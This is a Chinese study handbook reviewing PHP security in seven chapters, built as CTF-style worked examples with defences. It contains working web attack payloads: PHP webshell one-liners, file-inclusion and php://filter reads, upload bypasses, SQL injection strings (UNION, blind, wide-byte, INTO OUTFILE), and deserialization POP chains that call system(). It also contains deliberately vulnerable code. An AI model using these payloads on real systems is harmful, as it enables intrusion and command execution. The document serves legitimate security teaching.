# PHP 1–7 章 · 必须掌握清单 + 例题手册（40 题）

> 用途：自查复习用。⚠ = 审计重点。
> 读法：先看**第二部分**（9 个必背例题）→ 再看**第三部分**（分章例题 31 题）→ 最后用**第一部分**清单自查。

---

# 第一部分 · 1–7 章必须掌握清单

## 第 1 章 · PHP 基础

**必须能看懂**

1. `<?php ?>`、`<?= $x ?>`（等于 echo）、`//` `#` `/* */`
2. 变量 `$x`；PHP 是**弱类型 + 动态类型**，变量不声明，类型随值变
3. 8 种类型：`string` `int` `float` `bool` `array` `null` `object` `resource`
4. 类型转换：`(int)` `(string)` `(array)` `(bool)`；`intval` `floatval` `strval`；`settype`
5. **弱比较 `==`**：`0 == "a"` 为真（PHP7）、`"1e3" == "1000"` 为真、`null == false` 为真
6. **严格比较 `===`**：类型也要一样，安全写法
7. 8 个超全局：`$GLOBALS` `$_SERVER` `$_GET` `$_POST` `$_FILES` `$_COOKIE` `$_SESSION` `$_REQUEST` ⚠
8. `$_SERVER` 里 `HTTP_*` 全部**可伪造**，只有 `REMOTE_ADDR` 不可
9. 运算符：`.` 拼接、`??` 空合并、`?:` 三元简写
10. `and/or` 优先级**低于** `=`，`&&/||` 高于 `=` —— 经典坑
11. 流程：`if/elseif/else`、`switch`（用**松散比较**）⚠、`while` `for` `foreach` `break` `continue`
12. 函数作用域：函数内看不到全局变量，要用 `global $x` 或 `$GLOBALS['x']` ⚠
13. `static` 变量：函数内定义，跨调用保留
14. 可变函数 `$f('id')`、变量变量 `$$k` ⚠、可变属性 `$obj->$p`
15. `extract($_POST)` / `compact()` ⚠ —— 变量覆盖
16. 常量 `define()` / `const`；魔术常量 `__FILE__` `__DIR__` `__LINE__` `__FUNCTION__` `__CLASS__`
17. 错误控制 `@`（抑制报错）、`error_reporting`
18. 数组：索引/关联/多维、`[]` 简写、`list()`、`foreach ($a as $k => $v)`

**必须会的函数**

`isset` `empty` `unset` `intval` `strval` `is_numeric` `is_array` `is_string` `var_dump` `print_r` `define` `constant` `count`

**必须能答**

`md5("240610708")` 和 `md5("QNKCDZO")` 都是 `0e` 开头 → `==` 判等为真

---

## 第 2 章 · 字符串与正则

**必须能看懂**

1. **单引号**只认 `\\` `\'`；**双引号**解析变量和 `\n \t \r \x41 \101` ⚠
2. `"$arr[key]"` 不加引号会被当常量；`"{$x}"` 是常见写法
3. heredoc `<<<EOT`（解析变量）/ nowdoc `<<<'EOT'`（不解析）
4. 拼接 `.` 和 `.=`；`"1" + "1"` = 2（字符串转数字）
5. `strlen` 数**字节**，`mb_strlen` 数**字符** ⚠
6. `substr($s,$start,$len)`、`substr($s,-4)` 取后 4 字节 ⚠
7. `strpos($s,$needle)` 返回位置，**没找到返回 false，在第 0 位返回 0** ⚠
8. `str_replace($a,$b,$s)` 只扫一遍、**区分大小写**；`str_ireplace` 不区分 ⚠
9. `explode($sep,$s)` / `implode($sep,$arr)` / `str_split`
10. `trim` `ltrim` `rtrim` 只去**首尾**
11. `strtolower` `strtoupper` `ucfirst`
12. `addslashes` 转义 `' " \ NUL` 四个；`stripslashes` 还原
13. `htmlspecialchars` 转 `< > & " '` ⚠（XSS 防护）
14. `urlencode` / `urldecode` / `rawurlencode`
15. `sprintf('%d',$x)` 的 `%d` 强转整数（算防护）
16. 正则语法：`/` 定界符、`^ $ . * + ? [] () |`、`\d \w \s`
17. **5 个默认行为**：区分大小写、`.` 不匹配换行、`$` 允许结尾换行、贪婪、回溯上限 ⚠
18. 修饰符：`i` 忽略大小写、`m` 多行、`s` 让 `.` 匹配换行、`x` 忽略空白、**`e` 代码执行** ⚠

**必须会的函数**

`strlen` `substr` `strpos` `str_replace` `str_contains` `str_starts_with` `explode` `implode` `trim` `strtolower` `addslashes` `htmlspecialchars` `preg_match` `preg_replace` `preg_split` `preg_quote`

**必须能答**

- `str_replace('union','','ununionion')` = `union`
- `preg_match('/select/','SELECT')` = 0（没加 `/i`）
- `preg_match('/^[a-z]+$/','abc\n')` = 1（`$` 吃结尾换行）

---

## 第 3 章 · 文件与包含

**必须能看懂**

1. 路径：`./` 当前、`../` 上一级、`__DIR__` 当前文件目录、绝对路径
2. `include` / `require` / `include_once` / `require_once` 区别（失败时 include 只警告、require 报错停）⚠
3. 读文件：`file_get_contents` `readfile` `file()` `fopen/fread/fgets/fclose`
4. 写文件：`file_put_contents` `fopen('w')` `fwrite`
5. 判断：`file_exists` `is_file` `is_dir` `is_readable` `is_writable` `filesize`
6. 目录：`scandir` `glob` `opendir/readdir/closedir` `mkdir` `rmdir`
7. 改删：`unlink` `rename` `copy`
8. `php://filter`（读写流，常配 base64）⚠
9. `php://input`（读 POST 原始体）⚠
10. `data://` `file://` `phar://` `zip://` 伪协议 ⚠
11. 包含漏洞三种：**本地包含 LFI**、**远程包含 RFI**（需 `allow_url_include=On`）、**伪协议**
12. 后缀绕过：`?` `#` `%00`（PHP<5.3.4）、`/./`、双写 `.../`
13. 包含后能干什么：读源码（filter+base64）、写马（配 `php://input`）、日志包含、session 包含
14. `include` 会把文件**当 PHP 执行**，`file_get_contents` 只是**读文本** ⚠ 关键区别
15. `allow_url_fopen` / `allow_url_include` / `open_basedir` 三个配置限制
16. 截断：`%00` 老版本可用，PHP7 之后没有了

**必须会的函数**

`include` `require` `file_get_contents` `file_put_contents` `fopen` `fread` `fwrite` `fclose` `file` `unlink` `file_exists` `scandir` `glob` `pathinfo` `basename` `dirname` `realpath`

**必须能答**

`include('/var/www/html/' . $_GET['page'])` 传 `page=../../etc/passwd` 会读到什么？（能拼出路径就够）

---

## 第 4 章 · 上传处理

**必须能看懂**

1. `$_FILES['f']` 五个键：`name`（原名，用户可控）`type`（浏览器给的 MIME，可伪造）`tmp_name`（临时路径）`error`（错误码）`size` ⚠
2. `error` 八个值：0 成功 / 1 超 `upload_max_filesize` / 2 超表单 `MAX_FILE_SIZE` / 3 只传一半 / 4 没选文件 / 6 无临时目录 / 7 写盘失败 / 8 被扩展拦截
3. `move_uploaded_file($tmp, $dst)` 才真正落盘；`copy` 也能，但不检查来源
4. `is_uploaded_file($tmp)` 检查是不是真上传的
5. 前端 JS 校验 → **直接删掉/改包**就过
6. `Content-Type` 校验 → 改包里的头就过
7. 后缀**黑名单** → `php3 php4 php5 phtml pHp .php.` `.php%00` 各种绕
8. 后缀**白名单** → 要看有没有二次解析漏洞
9. `getimagesize()` 检查 → 图片马（在图片尾部加 PHP 代码）
10. **二次渲染** → 渲染后内容被改写，要找保留位置（GIF 注释块 / PNG IDAT）
11. `pathinfo($f, PATHINFO_EXTENSION)` 取后缀，注意 `1.php.jpg` 取到 `jpg`
12. 解析漏洞：Apache 从右往左解析未知后缀（`1.php.xxx` 当 php）、Nginx `%00` 截断、IIS `1.asp;.jpg`
13. 上传目录**可执行** + 文件名可控 = 直接 getshell ⚠
14. 上传目录**可穿越**（`name=../../shell.php`）= 任意位置写文件 ⚠

**必须会的函数**

`move_uploaded_file` `is_uploaded_file` `pathinfo` `basename` `getimagesize` `exif_imagetype` `mime_content_type` `finfo_file`

**必须能答**

给一段上传代码，说出：它检查了什么？漏了什么？马会落到哪个路径？

---

## 第 5 章 · OOP 与序列化

**必须能看懂**

1. `class` / `new` / `->`（对象访问）/ `::`（静态访问）
2. 可见性 `public` `protected` `private`（private 只在类内）
3. `__construct()` 构造（new 时跑）、`__destruct()` 析构（对象销毁时跑）⚠
4. **魔术方法全表**：`__toString` `__invoke` `__get` `__set` `__isset` `__unset` `__call` `__callStatic` `__clone` `__sleep` `__wakeup` `__serialize` `__unserialize` `__debugInfo` ⚠
5. `__wakeup` 在 `unserialize` 时**自动执行** ⚠ 反序列化的引信
6. `__destruct` 在**对象被回收**时执行 —— 反序列化链里常作终点
7. `__toString` 在对象被当字符串用时执行（如 `echo $obj`）
8. `static` 属性/方法、`self::` `parent::` `static::`
9. `extends` 继承、`abstract` 抽象类、`interface` 接口、`trait` 复用
10. `namespace` 命名空间、`use` 导入
11. 序列化格式：`O:4:"User":2:{s:4:"name";s:5:"admin";}` ⚠ 要能读懂
12. 类型字母：`s` 字符串、`i` 整数、`d` 小数、`b` 布尔、`a` 数组、`O` 对象、`N` null、`C` 自定义
13. `serialize()` / `unserialize()` ⚠
14. 反序列化链：`__wakeup` → 属性被控 → 触发 `__destruct`/`__toString` → 到达危险函数（`system`/`eval`/`file_put_contents`）
15. 属性可见性影响序列化后的键名：private 带 `%00类名%00`，protected 带 `%00*%00`
16. 绕过：`C:` 格式（实现 `Serializable`）、引用 `&`、大小写、`__wakeup` 属性数不匹配（CVE-2016-7124）
17. `phar://` 反序列化：phar 文件被 `file_exists`/`file_get_contents` 等**任何文件函数**访问时会自动反序列化 meta-data ⚠
18. POP 链 = 从"可控属性"走到"危险调用"的方法调用链
19. `__invoke` 让对象可以当函数调用 `$obj()`
20. `clone` 触发 `__clone`

**必须会的函数**

`serialize` `unserialize` `get_class` `get_object_vars` `class_exists` `method_exists` `property_exists` `var_export`

**必须能答**

给一段 `O:4:"User":2:{...}`，说出：类名、几个属性、每个属性的名字和值

---

## 第 6 章 · MySQL 查询与注入

**必须能看懂**

1. SELECT 骨架：`SELECT 列 FROM 表 WHERE 条件 GROUP BY HAVING ORDER BY LIMIT`
2. 执行顺序：`FROM → WHERE → GROUP BY → HAVING → SELECT → ORDER BY → LIMIT`
3. `UNION SELECT 1,2,3`：**列数必须相同**、类型要兼容
4. `UNION ALL` 不去重、`UNION` 去重
5. 注释三种：`-- `（**后面必须有空格**）`#`（**URL 里要写 %23**）`/* */`
6. 判断列数：`ORDER BY n` 递增直到报错；或 `UNION SELECT 1,2,3...` 试
7. 常用函数：`database()` `user()` `version()` `@@datadir` `@@version_compile_os`
8. `concat(a,b)` 拼接、`group_concat(列)` 一行输出多行
9. `load_file('/etc/passwd')` 读文件（需 FILE 权限）⚠
10. `INTO OUTFILE '/var/www/html/1.php'` 写文件 ⚠
11. `information_schema.schemata`（库名）`.tables`（表名）`.columns`（列名）⚠
12. 注入四型：**联合**（有回显）、**报错**（有报错）、**布尔盲注**（只回对/错）、**时间盲注**（什么都不回）
13. 布尔盲注零件：`and 1=1` / `and 1=2`、`substr()` `ascii()` `length()` `mid()`
14. 时间盲注零件：`and sleep(3)`、`and if(条件,sleep(3),0)`、`benchmark(1000000,md5(1))`
15. 堆叠注入：`;` 后接第二条语句（需 `multi_query`）
16. 报错注入：`extractvalue(1,concat(0x7e,(select database())))`、`updatexml`
17. 绕 WAF：大小写、双写、`/**/` 代替空格、`%0a` 换行、`+` 空格、内联注释 `/*!union*/`
18. 等价替换：`and`→`&&`、`or`→`||`、`=`→`like`/`regexp`、空格→`/**/`/`%09`/`%0a`
19. 数字型 vs 字符型：数字型不用闭合引号，字符型必须 `'` 闭合
20. `mysqli_real_escape_string` 在 **GBK 编码下失效**（宽字节）⚠

**必须会的函数**

`mysqli_connect` `mysqli_query` `mysqli_fetch_assoc` `mysqli_num_rows` `mysqli_real_escape_string` `mysqli_error` `mysqli_set_charset` `prepare` `bind_param` `execute`

**必须能答**

`SELECT * FROM t WHERE id=$x` 传 `x=1 union select 1,2,3` 会变成哪句完整 SQL？

---

## 第 7 章 · MySQL 信息库与权限

**必须能看懂**

1. `information_schema` 是**元数据库**，存所有库/表/列的名字 ⚠
2. 三张核心表：`SCHEMATA`（库）、`TABLES`（表）、`COLUMNS`（列）
3. `select schema_name from information_schema.schemata`
4. `select table_name from information_schema.tables where table_schema='库名'`
5. `select column_name from information_schema.columns where table_name='表名'`
6. `mysql.user` 表存账号密码
7. `password` 字段是哈希：MySQL 4.1 前 16 位、之后 41 位 `*` 开头
8. 权限：`GRANT` / `REVOKE`；查看 `show grants`
9. **FILE 权限** → 才能 `load_file` / `INTO OUTFILE` ⚠
10. `secure_file_priv`：为空 = 任意路径；为某目录 = 只能该目录；为 `NULL` = 禁止 ⚠
11. 读写文件四个条件：FILE 权限 + `secure_file_priv` 允许 + **绝对路径** + 目录可写
12. 提权路径：**UDF**（自定义函数调系统命令）、**写马**、**日志写马**（`general_log`）
13. `general_log_file` 写到 web 目录 → 执行过含 PHP 代码的 SQL → getshell ⚠
14. 高权限用户（root）+ 可写目录 = 直接 getshell

**必须会的语句**

`information_schema` 三表、`load_file`、`INTO OUTFILE`、`show databases` `show tables` `show columns`、`select @@secure_file_priv` `select @@datadir` `select user()`

**必须能答**

只有布尔回显（页面只显示"对/错"），要拿库名，写出**三步**（长度 → 逐字符 → 转 ascii）

---

# 第二部分 · 9 个重点例题（必背）

> 这是全书最核心的 9 个点，每个都是【代码 → 传什么 → 发生什么 → 结论】。
> 先看这 9 个，再看第三部分的分章例题。

---

## 1. 弱比较 `==`（第 1 章）★★★★★

```php
<?php
$a = $_GET['a'];
$b = $_GET['b'];
if ($a != $b && md5($a) == md5($b)) {
    echo "flag{...}";
}
```

**传**：`?a=QNKCDZO&b=240610708`

**发生什么**：

```
md5("QNKCDZO")   = 0e830400451993494058024219903391
md5("240610708") = 0e462097431906509019562988736854
```

两个都是 `0e` 开头 → PHP 把它们当**科学计数法** → **都等于 0** → `0 == 0` 为真。
而 `QNKCDZO != 240610708` 也成立，两个条件同时满足 → 拿到 flag。

> **结论**：`==` 遇到 `0e` 开头的字符串，会当数字比。
> **防御**：`===` 或 `hash_equals()`。

---

## 2. 变量覆盖 `$$k` / `extract`（第 1 章）★★★★★

```php
<?php
extract($_GET);
if ($admin === '1') {
    echo "你是管理员";
}
```

**传**：`?admin=1`

**发生什么**：`extract($_GET)` 把 `admin=1` 变成 `$admin = '1'`。代码里本来没有 `$admin` 这个变量，**是你造出来的**。

另一种写法：

```php
<?php
foreach ($_POST as $k => $v) {
    $$k = $v;          // 键名当变量名
}
echo $admin;           // POST 里传 admin=1 就有值
```

> **结论**：`extract()` / `$$k` 让**用户决定变量名**。任何"本该是内部变量"的东西，都能被外部赋值。
> **防御**：不用 `extract`，明确写 `$a = $_GET['a'] ?? '';`。

---

## 3. `strpos` 返回 0（第 2 章）★★★★★

```php
<?php
if (!strpos($_GET['f'], 'flag')) {
    die('禁止访问');
}
echo file_get_contents($_GET['f']);
```

**传 A**：`?f=flag.php` → `strpos` 返回 **`0`**（第 0 位就是 flag）→ `!0` = **true** → 被拦。

**传 B**：`?f=./flag.php` → `strpos` 返回 **`2`** → `!2` = false → **放行**，读到文件。

> **结论**：`strpos` 找不到返回 `false`，找到在第 0 位返回 `0`。而 `!0` 和 `!false` 都是 true —— 两者被混为一谈。
> **防御**：`if (strpos(...) === false)`。

---

## 4. `str_replace` 只扫一遍（第 2 章）★★★★★

```php
<?php
$x = str_replace('select', '', $_GET['x']);
$sql = "SELECT * FROM t WHERE name='$x'";
```

**传**：`?x=selselectect`

**发生什么**：

```
原始：  s e l [s e l e c t] e c t
删中间那个 select：s e l + e c t = select
```

删完之后，**又拼出一个完整的 `select`**。

> **结论**：删除型过滤只扫一遍，用**双写**（`selselectect`、`ununionion`）就能还原关键词。
> 同理：`str_replace('../','', ...)` 用 `....//` 绕。

---

## 5. `include` 执行 vs `file_get_contents` 只读（第 3 章）★★★★★

假设有文件 `shell.php`，内容是 `<?php system('id'); ?>`

**写法 A**：

```php
<?php
include($_GET['p']);
```

**传**：`?p=shell.php` → **执行了** → 页面输出 `uid=0(root) gid=0(root)`

**写法 B**：

```php
<?php
echo file_get_contents($_GET['p']);
```

**传**：`?p=shell.php` → **原样打印** → 页面显示 `<?php system('id'); ?>`

> **结论**：这两个函数的差别是整个第 3 章的命门 ——
> - `include` = 把文件**当 PHP 代码跑**
> - `file_get_contents` = 把文件**当文本读出来**
> 所以包含漏洞能 getshell，任意文件读取只能看源码。

---

## 6. 上传：文件名是用户给的（第 4 章）★★★★★

```php
<?php
$name = $_FILES['f']['name'];                 // 用户电脑上的文件名
$tmp  = $_FILES['f']['tmp_name'];             // 服务器临时路径
move_uploaded_file($tmp, 'upload/' . $name);  // 用原名搬过去
```

**传**：上传文件，文件名改成 `shell.php`

**发生什么**：文件落到 `upload/shell.php`。访问 `http://站点/upload/shell.php` → **PHP 被解析执行**。

**如果代码加了** `if (pathinfo($name, PATHINFO_EXTENSION) != 'jpg') die();`
**传**：`shell.php.jpg` —— 后缀是 `jpg`，过了。但 Apache 可能仍按 `.php` 解析（多后缀解析漏洞）。

> **结论**：`$_FILES['name']` 完全由用户决定，**改个文件名就绕过了"你以为"的限制**。

---

## 7. `__wakeup` 自动执行（第 5 章）★★★★★

```php
<?php
class User {
    public $name;
    public function __wakeup() {
        system('echo ' . $this->name);
    }
}
unserialize($_GET['d']);
```

**传**：`?d=O:4:"User":1:{s:4:"name";s:2:"id";}`

**发生什么**：

```
unserialize 看到 O:4:"User"  → 造一个 User 对象
            看到 1 个属性    → name = "id"
            造完立刻调 __wakeup()  ← 自动，不需要你调
            → system('echo id')  → 执行了
```

> **结论**：`unserialize` 不是"读取数据"，它**会自动触发魔术方法**。能传序列化字符串 = 能触达 `__wakeup`/`__destruct` 里的代码。
> 格式：`O:类名长度:"类名":属性个数:{s:键长:"键";值}`

---

## 8. `UNION` + 注释（第 6 章）★★★★★

原句：

```php
$sql = "SELECT * FROM news WHERE id=$id";
```

**传**：`?id=1 union select 1,2,3 -- -`

**拼出来**：

```sql
SELECT * FROM news WHERE id=1 union select 1,2,3 -- -
```

**发生什么**：

- `union select 1,2,3` 把第二条查询的结果**拼到第一条后面**
- `-- ` 把后面多余的东西**注释掉**（注意 `--` 后面**必须有空格**，所以写 `-- -`）

> **结论**：所有 SQL 注入 payload 的结尾 `-- -` `#` `%23`，目的都是**截断后半句**。
> 而 `union select 1,2,3` 的列数必须和原查询**一样多**，否则报错。

---

## 9. 布尔盲注：没有回显也能问出来（第 6、7 章）★★★★

```php
<?php
$id = $_GET['id'];
$sql = "SELECT * FROM news WHERE id=$id";
$r = mysqli_query($conn, $sql);
if (mysqli_num_rows($r) > 0) {
    echo "文章存在";
} else {
    echo "文章不存在";
}
```

**传**：`?id=1 and length(database())>5`

- 库名长度 > 5 → 输出"文章存在"
- 长度 ≤ 5 → 输出"文章不存在"

**于是**页面只回两句话，但**每一问都能得到一个是/否**：

```
length(database())>5     → 存在   长度>5
length(database())>10    → 不存在 长度≤10
length(database())>7     → 存在   长度>7
... 最后确定长度=8
然后 substr(database(),1,1)='a' → 一位一位猜字符
```

> **结论**：盲注不是"看不到结果就没法打"，而是**把"查询结果"变成"是/否"再一位一位问**。
> 三个零件：`length()` 问长度、`substr()` 取一位、`ascii()` 转成数字比较。

---

# 第三部分 · 分章例题（31 题）

> 每章 4–6 题，统一格式：**代码 → 传什么 → 发生什么 → 关键**。
> 不要求你会写 payload，只要求你能顺着读下来。

---

## 第 1 章 · PHP 基础（4 题）

> 这一章只为两件事服务：**看懂弱类型**、**看懂变量是谁造的**。

### 例 1-1：弱比较 `==` 与 `0e` 碰撞

```php
<?php
$a = $_GET['a'];
$b = $_GET['b'];
if ($a != $b && md5($a) == md5($b)) {
    echo "flag{...}";
}
```

**传**：`?a=QNKCDZO&b=240610708`

**发生什么**：
```
md5("QNKCDZO")   = 0e830400451993494058024219903391
md5("240610708") = 0e462097431906509019562988736854
```
两个都是 `0e` 开头 → PHP 当科学计数法 → **都等于 0** → `0 == 0` 为真。
同时 `QNKCDZO != 240610708` 也成立 → 两个条件都满足。

> **关键**：`==` 遇到 `0e` 开头的字符串会当数字比。防御用 `===` 或 `hash_equals()`。

---

### 例 1-2：`extract` 变量覆盖

```php
<?php
extract($_GET);
if ($admin === '1') {
    echo "你是管理员";
}
```

**传**：`?admin=1`

**发生什么**：`extract($_GET)` 把 `admin=1` 变成 `$admin = '1'`。代码里本来没有 `$admin`，**是你造出来的**。

> **关键**：`extract` 让用户决定变量名。任何"内部变量"都可能被外部赋值。

---

### 例 1-3：`$$k` 变量变量

```php
<?php
foreach ($_POST as $k => $v) {
    $$k = $v;
}
echo $admin;
```

**传**：POST 里加一个 `admin=1`

**发生什么**：`$k = 'admin'` → `$$k` 就是 `$admin` → 被赋值为 `1` → `echo` 输出 1。

> **关键**：和 `extract` 同一个效果。看到 `$$` 就想到"变量名可控"。

---

### 例 1-4：`switch` 用的是松散比较

```php
<?php
switch ($_GET['x']) {
    case 'admin':
        echo "flag";
        break;
    default:
        echo "no";
}
```

**传**：`?x=0`

**发生什么**：`switch` 内部用 `==` 比较 → `0 == 'admin'` 在 PHP 7 里为 **true**（字符串转成 0）→ 进入 `case 'admin'` → 输出 flag。

> **关键**：`switch` 不是严格比较。传 0 就能匹配任意纯字符串的 case。

---

## 第 2 章 · 字符串与正则（4 题）

> 这一章只为一件坏事服务：**过滤看起来做了，其实能绕**。

### 例 2-1：`strpos` 返回 0

```php
<?php
if (!strpos($_GET['f'], 'flag')) {
    die('禁止访问');
}
echo file_get_contents($_GET['f']);
```

**传 A**：`?f=flag.php` → `strpos` 返回 **`0`** → `!0` = true → 被拦。
**传 B**：`?f=./flag.php` → `strpos` 返回 **`2`** → `!2` = false → 放行。

> **关键**：位置 0 和"没找到（false）"被混为一谈。判断必须写 `=== false`。

---

### 例 2-2：`str_replace` 只扫一遍

```php
<?php
$x = str_replace('select', '', $_GET['x']);
$sql = "SELECT * FROM t WHERE name='$x'";
```

**传**：`?x=selselectect`

**发生什么**：
```
s e l [s e l e c t] e c t   ← 删掉中间的 select
剩下：s e l + e c t = select  ← 又拼回一个完整的 select
```

> **关键**：删除型过滤只扫一遍 → **双写**还原关键词。路径穿越同理用 `....//` 绕。

---

### 例 2-3：正则的 `$` 吃结尾换行 + 没加 `/i`

```php
<?php
if (!preg_match('/^[a-z]+$/', $_GET['x'])) {
    die('只能是小写字母');
}
echo "通过";
```

**传**：`?x=abc%0a`
**发生什么**：`$` 默认允许结尾有一个换行 → `abc` 加换行后匹配成功 → 通过。

```php
<?php
if (preg_match('/select/', $_GET['x'])) {
    die('检测到注入');
}
```

**传**：`?x=SELECT`
**发生什么**：没加 `/i` → 区分大小写 → 匹配失败 → 放行。

> **关键**：`$` 允许结尾换行；`^...$` 不如 `\A...\z` 严格；没 `/i` 就能用大小写绕。

---

### 例 2-4：`addslashes` 安全，但 GBK 下失效

```php
<?php
mysqli_query($conn, "SET NAMES gbk");        // ← 问题在这行
$s = addslashes($_GET['s']);
mysqli_query($conn, "SELECT * FROM t WHERE a='$s'");
```

**传**：`?s=%df%27`

**发生什么**：
```
你传的字节： DF 27
addslashes 在 27 前插 5C → DF 5C 27
GBK 解析：DF 5C 是一个汉字，"運"，剩下 27 是裸引号
→ 引号没被转义 → 闭合成功
```

> **关键**：不是 `addslashes` 的错，是 **PHP 用 UTF-8 处理、MySQL 用 GBK 解析** 的错。统一 `utf8mb4` 即可。

---

## 第 3 章 · 文件与包含（4 题）

> 这一章只为区分一件事：**"执行"和"读取"是两个完全不同的后果**。

### 例 3-1：`include` 执行 vs `file_get_contents` 只读

假设 `shell.php` 内容是 `<?php system('id'); ?>`

```php
<?php
include($_GET['p']);
```
**传**：`?p=shell.php` → **执行** → 页面输出 `uid=0(root)...`

```php
<?php
echo file_get_contents($_GET['p']);
```
**传**：`?p=shell.php` → **原样打印** → 页面显示 `<?php system('id'); ?>`

> **关键**：`include` 当代码跑，`file_get_contents` 当文本读。所以包含漏洞能 getshell，任意文件读取只能看源码。

---

### 例 3-2：`../` 路径穿越

```php
<?php
$page = $_GET['page'];
include('/var/www/html/' . $page);
```

**传**：`?page=../../etc/passwd`

**拼出来的路径**：
```
/var/www/html/../../etc/passwd
= /var/etc/passwd
```
（`../` 每多一层就往上退一级；实际要按目录层级算）

**要看三个东西**：能不能包含到目标文件、目标文件是不是 PHP、包含后会不会回显。

> **关键**：只要路径是"目录 + 用户输入"拼起来的，就一定存在穿越。

---

### 例 3-3：`php://filter` 读 PHP 源码

```php
<?php
include($_GET['page']);
```

**传**：`?page=php://filter/convert.base64-encode/resource=flag.php`

**发生什么**：`include` 会**执行** PHP 文件，直接包含 `flag.php` 只输出执行结果。用 `php://filter` 套一层 base64 编码 → 文件内容被当**数据**读出来，不执行 → 页面输出一段 base64 → 解码得到源码。

> **关键**：这是"读源码"的标准手法，CTF 里最高频的一招。

---

### 例 3-4：写马

```php
<?php
$c = $_POST['c'];
$f = $_GET['f'];
file_put_contents($f, $c);
```

**传**：`?f=shell.php` + POST `c=<?php system($_GET['x']); ?>`

**发生什么**：在网站目录下写出一个 `shell.php`，之后访问 `shell.php?x=id` 就能执行命令。

> **关键**：`file_put_contents` 两个参数都可控 = 任意位置写任意内容。

---

## 第 4 章 · 上传（4 题）

> 这一章只为识破一件事：**你以为的"检查"，其实都能伪造**。

### 例 4-1：文件名是用户给的

```php
<?php
$name = $_FILES['f']['name'];                 // 用户电脑上的文件名
$tmp  = $_FILES['f']['tmp_name'];             // 服务器临时路径
move_uploaded_file($tmp, 'upload/' . $name);  // 用原名搬过去
```

**传**：上传一个文件，文件名改成 `shell.php`

**发生什么**：文件落到 `upload/shell.php` → 访问 `/upload/shell.php` → 执行。

> **关键**：`$_FILES['name']` 完全可控。不加检查 = 直接 getshell。

---

### 例 4-2：后缀黑名单绕过

```php
<?php
$n = $_FILES['f']['name'];
$ext = pathinfo($n, PATHINFO_EXTENSION);
if (in_array($ext, ['php', 'php3', 'php4'])) {
    die('不允许');
}
move_uploaded_file($_FILES['f']['tmp_name'], 'upload/' . $n);
```

**传**：文件名 `shell.php5` 或 `shell.phtml` 或 `shell.pHp`

**发生什么**：`php5` `phtml` 都不在黑名单里 → 落盘 → Apache 默认仍会把这些后缀当 PHP 解析。

> **关键**：**黑名单必漏**。要么白名单，要么干脆不许上传可执行后缀。

---

### 例 4-3：Content-Type 伪造

```php
<?php
if ($_FILES['f']['type'] != 'image/jpeg') {
    die('只允许图片');
}
move_uploaded_file($_FILES['f']['tmp_name'], 'upload/' . $_FILES['f']['name']);
```

**传**：用 Burp 抓包，保留 `Content-Type: image/jpeg`，文件名写 `shell.php`

**发生什么**：`$_FILES['type']` 就是**浏览器发过来的那个头**，改包就能改 → 检查通过 → 落盘 shell.php。

> **关键**：`type` 是客户端说的，不是服务器验的。该用 `finfo_file` 或 `getimagesize` 看**文件内容**。

---

### 例 4-4：图片马

```php
<?php
if (!getimagesize($_FILES['f']['tmp_name'])) {
    die('不是图片');
}
move_uploaded_file($_FILES['f']['tmp_name'], 'upload/' . $_FILES['f']['name']);
```

**传**：一张正常 jpg，尾部追加 `<?php system($_GET['x']); ?>`，文件名 `shell.php`

**发生什么**：`getimagesize` 只看文件头，是合法 jpg → 通过 → 存成 `shell.php` → 访问 `shell.php?x=id` → 执行。

> **关键**：图片马要配合"后缀没被拦"或"解析漏洞"才能跑起来。

---

## 第 5 章 · OOP 与序列化（6 题）

> 这一章不是为了学面向对象，是为了第 16 章（反序列化漏洞）打地基。
> 你要能做到三件事：①读懂 `O:4:"User":...` ②知道哪个魔术方法在什么时候**自动**跑 ③能串一条两跳的链。

### 先记住三个自动时机

| 什么时候 | 自动调用 | 注意 |
|---|---|---|
| `new User()` | `__construct()` | 正常创建 |
| `unserialize($s)` | **`__wakeup()`** | ⚠ **不调 __construct！** |
| 对象销毁（脚本结束/无引用） | `__destruct()` | ⚠ 链的终点 |

**记住：`unserialize` 不执行构造函数，只执行 `__wakeup`。**

### 序列化格式

```php
class User { public $name = 'admin'; public $age = 18; }
echo serialize(new User());
// O:4:"User":2:{s:4:"name";s:5:"admin";s:3:"age";i:18;}
```

| 片段 | 含义 |
|---|---|
| `O` | 类型 = object |
| `4` | 类名长度 |
| `"User"` | 类名 |
| `2` | 属性个数 |
| `s:4:"name"` | 键：字符串，长度 4 |
| `s:5:"admin"` | 值：字符串，长度 5 |
| `i:18` | 值：整数 |

**类型字母**：`s` 字符串 / `i` 整数 / `d` 小数 / `b` 布尔 / `N` null / `a` 数组 / `O` 对象 / `C` 自定义

**私有属性键名带 NUL**：private → `%00类名%00属性名`，protected → `%00*%00属性名`

---

### 例 5-1：读懂这个字符串（纯读）

```
O:3:"Cat":2:{s:4:"name";s:3:"tom";s:3:"age";i:3;}
```

**答**：类名 `Cat`，2 个属性；`name` = 字符串 `tom`；`age` = 整数 `3`。

---

### 例 5-2：`__destruct` 自动执行

```php
class Del {
    public $file = '/tmp/test.txt';
    public function __destruct() {
        unlink($this->file);
    }
}
unserialize($_GET['d']);
```

**传**：`?d=O:3:"Del":1:{s:4:"file";s:10:"/tmp/flag1";}`

**发生什么**：
1. `unserialize` 造出 `Del` 对象，`file = /tmp/flag1`
2. `unserialize` 不调 `__construct`，也不调其他方法
3. 脚本结束，对象销毁 → **`__destruct` 自动跑** → `unlink('/tmp/flag1')`

> **关键**：你只传了一个字符串，什么都没"调用"，文件就被删了。

---

### 例 5-3：`__toString` 被 `echo` 触发

```php
class Cmd {
    public $c = 'whoami';
    public function __toString() {
        return shell_exec($this->c);
    }
}
echo unserialize($_GET['d']);
```

**传**：`?d=O:3:"Cmd":1:{s:1:"c";s:2:"id";}`

**发生什么**：`echo` 一个对象 → PHP 找 `__toString` → 返回 `shell_exec('id')` 的结果 → 执行。

> **关键**：`echo $obj`、`$obj . "x"`、`strlen($obj)` 这些"把对象当字符串用"的地方，都会触发 `__toString`。

---

### 例 5-4：两跳 POP 链

```php
class A {
    public $obj;
    public function __destruct() {
        $this->obj->run();      // 调 obj 的 run()
    }
}
class B {
    public $cmd;
    public function run() {
        system($this->cmd);     // 危险函数
    }
}
unserialize($_GET['d']);
```

**要构造**：A 的 `obj` = 一个 B 对象；B 的 `cmd` = `id`

**payload**：
```
O:1:"A":1:{s:3:"obj";O:1:"B":1:{s:3:"cmd";s:2:"id";}}
```

**调用链**：
```
unserialize 造 A
  └─ A.obj = B 对象（B.cmd = "id"）
脚本结束，A 被销毁
  └─ A::__destruct() → $this->obj->run()
      └─ 实际调 B::run() → system("id")
```

